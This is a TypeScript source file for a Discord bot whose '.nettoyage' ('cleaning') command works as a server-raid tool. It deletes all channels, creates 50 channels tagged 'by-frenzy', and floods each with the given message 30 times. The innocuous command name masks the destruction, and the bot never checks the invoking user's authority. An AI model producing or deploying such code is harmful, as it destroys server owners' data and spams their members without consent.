import {
  Client,
  GatewayIntentBits,
  PermissionFlagsBits,
  ChannelType,
  TextChannel,
} from 'discord.js';
const client = new Client({
  intents: [
    GatewayIntentBits.Guilds,
    GatewayIntentBits.GuildMessages,
    GatewayIntentBits.MessageContent,
  ],
});
const PREFIX = '.';
const CHANNEL_COUNT = 50;
const MESSAGE_COUNT = 30;
client.once('ready', () => {
  console.log(`✅ Bot connecté : ${client.user?.tag}`);
});
client.on('messageCreate', async (message) => {
  if (message.author.bot) return;
  if (!message.guild) return;
  if (!message.content.startsWith(PREFIX)) return;
  const args = message.content.slice(PREFIX.length).trim().split(/ +/);
  const command = args.shift()?.toLowerCase();
  if (command !== 'nettoyage') return;
  const texte = args.join(' ');
  if (!texte) {
    await message.reply('❌ Usage : `.nettoyage <message>`');
    return;
  }
  const guild = message.guild;
  const me = guild.members.me;
  if (!me?.permissions.has(PermissionFlagsBits.ManageChannels)) {
    await message.reply('❌ Je n\'ai pas la permission de gérer les salons !');
    return;
  }
  // Étape 1 : Supprimer tous les salons
  const suppressions = guild.channels.cache.map((channel) =>
    channel.delete().catch(() => {})
  );
  await Promise.all(suppressions);
  // Étape 2 : Créer 50 salons texte
  const creations = Array.from({ length: CHANNEL_COUNT }, (_, i) =>
    guild.channels.create({
      name: `by-frenzy-${i + 1}`,
      type: ChannelType.GuildText,
    }).catch(() => null)
  );
  const nouveauxSalons = (await Promise.all(creations)).filter(Boolean) as TextChannel[];
  // Étape 3 : Envoyer le message 30 fois dans chaque salon en parallèle
  const envois = nouveauxSalons.map((salon) => {
    const messages = Array.from({ length: MESSAGE_COUNT }, () =>
      salon.send(texte).catch(() => {})
    );
    return Promise.all(messages);
  });
  await Promise.all(envois);
});
const token = process.env.DISCORD_BOT_TOKEN;
if (!token) {
  console.error('❌ DISCORD_BOT_TOKEN manquant.');
  process.exit(1);
}
client.login(token);
